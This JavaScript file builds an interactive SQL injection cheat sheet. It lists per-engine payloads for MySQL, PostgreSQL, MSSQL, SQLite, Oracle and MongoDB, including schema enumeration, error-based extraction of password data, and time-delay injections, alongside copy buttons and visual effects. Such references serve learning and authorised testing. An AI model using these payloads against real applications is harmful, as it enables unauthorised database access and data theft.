/*************************************************
 * SNOW SQLi Cheat Sheet – FULL JS
 * UI Enhancements + Full Data
 *************************************************/

/* ========= HELPERS ========= */
function section(title, body) {
  return `<div class="section"><h2>${title}</h2>${body}</div>`;
}

/* ========= DATABASE DATA ========= */
const data = {

mysql: `
${section("String Concatenation", `
<div class="code">'foo' 'bar'   ← space required</div>
<div class="code">CONCAT('foo','bar')</div>`)}
${section("Substring", `<div class="code">SUBSTRING('foobar',4,2)</div>`)}
${section("Comments", `
<div class="code">-- comment   ← space required</div>
<div class="code"># comment</div>
<div class="code">/* comment */</div>`)}
${section("Database Version", `<div class="code">SELECT @@version</div>`)}
${section("Database Contents", `
<div class="code">SELECT * FROM information_schema.tables</div>
<div class="code">SELECT * FROM information_schema.columns WHERE table_name='users'</div>`)}
${section("Conditional Errors", `<div class="code">SELECT IF(1=1,1/0,'a')</div>`)}
${section("Extracting Data via Visible Error Messages", `
<div class="code">EXTRACTVALUE(1, CONCAT(0x7e, database()))</div>`)}
${section("Batched (or Stacked) Queries", `<div class="code">QUERY1; QUERY2 (API-dependent)</div>`)}
${section("Time Delays", `<div class="code">SELECT SLEEP(10)</div>`)}
${section("Conditional Time Delays", `<div class="code">SELECT IF(1=1,SLEEP(10),'a')</div>`)}
${section("Why This Works", `<p class="explain">Unsanitized user input is directly concatenated into SQL queries.</p>`)}
${section("Warnings / Limitations", `<p class="warn">Some error-based techniques are restricted in newer MySQL versions.</p>`)}
${section("Commonly Used In", `<p class="use">Login pages, search boxes, filters</p>`)}
`,

postgres: `
${section("String Concatenation", `<div class="code">'foo' || 'bar'</div>`)}
${section("Substring", `<div class="code">SUBSTRING('foobar',4,2)</div>`)}
${section("Comments", `<div class="code">-- comment</div><div class="code">/* comment */</div>`)}
${section("Database Version", `<div class="code">SELECT version()</div>`)}
${section("Database Contents", `<div class="code">SELECT * FROM information_schema.tables</div>`)}
${section("Conditional Errors", `<div class="code">SELECT CASE WHEN (1=1) THEN 1/(SELECT 0) END</div>`)}
${section("Extracting Data via Visible Error Messages", `<div class="code">CAST((SELECT password FROM users LIMIT 1) AS int)</div>`)}
${section("Batched (or Stacked) Queries", `<div class="code">QUERY1; QUERY2</div>`)}
${section("Time Delays", `<div class="code">SELECT pg_sleep(10)</div>`)}
${section("Conditional Time Delays", `<div class="code">SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END</div>`)}
${section("Why This Works", `<p class="explain">PostgreSQL throws strict type-casting errors.</p>`)}
${section("Warnings / Limitations", `<p class="warn">Errors may be hidden in production.</p>`)}
${section("Commonly Used In", `<p class="use">Modern web apps, APIs</p>`)}
`,

mssql: `
${section("String Concatenation", `<div class="code">'foo' + 'bar'</div>`)}
${section("Substring", `<div class="code">SUBSTRING('foobar',4,2)</div>`)}
${section("Comments", `<div class="code">-- comment</div>`)}
${section("Database Version", `<div class="code">SELECT @@version</div>`)}
${section("Database Contents", `<div class="code">SELECT * FROM information_schema.tables</div>`)}
${section("Conditional Errors", `<div class="code">SELECT CASE WHEN (1=1) THEN 1/0 END</div>`)}
${section("Extracting Data via Visible Error Messages", `<div class="code">SELECT 'a' WHERE 1=(SELECT 'secret')</div>`)}
${section("Batched (or Stacked) Queries", `<div class="code">QUERY1; QUERY2</div>`)}
${section("Time Delays", `<div class="code">WAITFOR DELAY '0:0:10'</div>`)}
${section("Conditional Time Delays", `<div class="code">IF (1=1) WAITFOR DELAY '0:0:10'</div>`)}
${section("Why This Works", `<p class="explain">MSSQL supports stacked queries and detailed errors.</p>`)}
${section("Warnings / Limitations", `<p class="warn">Some drivers disable stacked queries.</p>`)}
${section("Commonly Used In", `<p class="use">Enterprise & .NET apps</p>`)}
`,

sqlite: `
${section("String Concatenation", `<div class="code">'foo' || 'bar'</div>`)}
${section("Substring", `<div class="code">SUBSTR('foobar',4,2)</div>`)}
${section("Comments", `<div class="code">-- comment</div>`)}
${section("Database Version", `<div class="code">SELECT sqlite_version()</div>`)}
${section("Database Contents", `
<div class="code">SELECT name FROM sqlite_master WHERE type='table'</div>
<div class="code">PRAGMA table_info(users)</div>`)}
${section("Conditional Errors", `<div class="code">SELECT CASE WHEN (1=1) THEN 1/0 END</div>`)}
${section("Extracting Data via Visible Error Messages", `<div class="code">CAST((SELECT sql FROM sqlite_master) AS int)</div>`)}
${section("Batched (or Stacked) Queries", `<div class="code">QUERY1; QUERY2</div>`)}
${section("Time Delays", `<div class="code">randomblob(100000000)</div>`)}
${section("Conditional Time Delays", `<div class="code">CASE WHEN (1=1) THEN randomblob(999999999) END</div>`)}
${section("Why This Works", `<p class="explain">SQLite is lightweight with minimal execution limits.</p>`)}
${section("Warnings / Limitations", `<p class="warn">Limited error verbosity.</p>`)}
${section("Commonly Used In", `<p class="use">Mobile & desktop apps</p>`)}
`,

oracle: `
${section("String Concatenation", `<div class="code">'foo' || 'bar'</div>`)}
${section("Substring", `<div class="code">SUBSTR('foobar',4,2)</div>`)}
${section("Comments", `<div class="code">-- comment</div>`)}
${section("Database Version", `
<div class="code">SELECT banner FROM v$version</div>
<div class="code">SELECT version FROM v$instance</div>`)}
${section("Database Contents", `
<div class="code">SELECT * FROM all_tables</div>
<div class="code">SELECT * FROM all_tab_columns WHERE table_name='USERS'</div>`)}
${section("Conditional Errors", `<div class="code">SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) END FROM dual</div>`)}
${section("Extracting Data via Visible Error Messages", `<div class="code">SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) END FROM dual</div>`)}
${section("Batched (or Stacked) Queries", `<div class="code">❌ Not supported</div>`)}
${section("Time Delays", `<div class="code">dbms_pipe.receive_message('a',10)</div>`)}
${section("Conditional Time Delays", `<div class="code">SELECT CASE WHEN (1=1) THEN dbms_pipe.receive_message('a',10) END FROM dual</div>`)}
${section("Why This Works", `<p class="explain">Oracle evaluates expressions strictly and exposes arithmetic errors.</p>`)}
${section("Warnings / Limitations", `<p class="warn">Requires FROM dual and sufficient privileges.</p>`)}
${section("Commonly Used In", `<p class="use">Banking, government, legacy systems</p>`)}
`,

mongo: `
${section("String Concatenation", `<div class="code">"foo" + "bar"</div>`)}
${section("Substring", `<div class="code">substr("foobar",3,2)</div>`)}
${section("Comments", `<div class="code">/* comment */</div>`)}
${section("Database Version", `<div class="code">db.version()</div>`)}
${section("Database Contents", `
<div class="code">show collections</div>
<div class="code">db.users.find()</div>`)}
${section("Conditional Errors", `<div class="code">N/A (NoSQL)</div>`)}
${section("Extracting Data via Visible Error Messages", `<div class="code">N/A (NoSQL)</div>`)}
${section("Batched (or Stacked) Queries", `<div class="code">N/A</div>`)}
${section("Time Delays", `<div class="code">{ "$where": "sleep(5000)" }</div>`)}
${section("Conditional Time Delays", `<div class="code">{ "$where": "this.x && sleep(5000)" }</div>`)}
${section("Why This Works", `<p class="explain">NoSQL injections abuse JSON logic evaluation.</p>`)}
${section("Warnings / Limitations", `<p class="warn">$where often disabled in production.</p>`)}
${section("Commonly Used In", `<p class="use">Node.js APIs</p>`)}
`
};

/* ========= UI LOGIC ========= */
let activeHTML = "";
let dbOrder = ["mysql","postgres","mssql","sqlite","oracle","mongo"];
let currentIndex = 0;

/* Show DB */
function showDB(db) {
  currentIndex = dbOrder.indexOf(db);
  const c = document.getElementById("content");
  c.classList.remove("content");
  void c.offsetWidth;
  c.classList.add("content");
  activeHTML = data[db];
  c.innerHTML = activeHTML;
  enhanceCodeBlocks();
}

/* Search */
function filterContent() {
  const q = document.getElementById("searchBox").value.toLowerCase();
  document.getElementById("content").innerHTML =
    activeHTML.split("</div>").filter(b => b.toLowerCase().includes(q)).join("</div>");
  enhanceCodeBlocks();
}

/* Copy Buttons */
function enhanceCodeBlocks() {
  document.querySelectorAll(".code").forEach(block => {
    if (block.querySelector(".copy-btn")) return;

    const btn = document.createElement("button");
    btn.className = "copy-btn";
    btn.innerText = "Copy";

    btn.onclick = () => {
      // Clone node to avoid modifying DOM
      const clone = block.cloneNode(true);

      // Remove the copy button from clone
      const copyBtn = clone.querySelector(".copy-btn");
      if (copyBtn) copyBtn.remove();

      // Copy only payload text
      const text = clone.innerText.trim();
      navigator.clipboard.writeText(text);

      btn.innerText = "✓";
      setTimeout(() => btn.innerText = "Copy", 1000);
    };

    block.appendChild(btn);
  });
}

/* CRT Toggle */
function toggleCRT() {
  document.body.classList.toggle("crt");
}

/* MATRIX MODE */
const canvas = document.getElementById("matrix");
const ctx = canvas.getContext("2d");
let matrixOn = false;
let cols, drops;

function toggleMatrix() {
  matrixOn = !matrixOn;
  canvas.style.display = matrixOn ? "block" : "none";
}

function initMatrix() {
  canvas.width = innerWidth;
  canvas.height = innerHeight;
  cols = Math.floor(canvas.width / 20);
  drops = Array(cols).fill(1);
}

function drawMatrix() {
  if (!matrixOn) return;
  ctx.fillStyle = "rgba(0,0,0,0.1)";
  ctx.fillRect(0,0,canvas.width,canvas.height);
  ctx.fillStyle = "#22c55e";
  ctx.font = "16px monospace";
  drops.forEach((y,i)=>{
    const char = String.fromCharCode(0x30A0 + Math.random()*96);
    ctx.fillText(char, i*20, y*20);
    drops[i] = y*20 > canvas.height && Math.random() > 0.975 ? 0 : y+1;
  });
}

setInterval(drawMatrix, 50);
window.onresize = initMatrix;
initMatrix();

/* MOBILE GESTURES */
let startX = 0, startY = 0;

document.addEventListener("touchstart", e => {
  startX = e.touches[0].clientX;
  startY = e.touches[0].clientY;
});

document.addEventListener("touchend", e => {
  const dx = e.changedTouches[0].clientX - startX;
  const dy = e.changedTouches[0].clientY - startY;

  if (Math.abs(dx) > 60 && Math.abs(dx) > Math.abs(dy)) {
    currentIndex += dx < 0 ? 1 : -1;
    currentIndex = (currentIndex + dbOrder.length) % dbOrder.length;
    showDB(dbOrder[currentIndex]);
  }

  if (dy > 80) toggleMatrix();
});
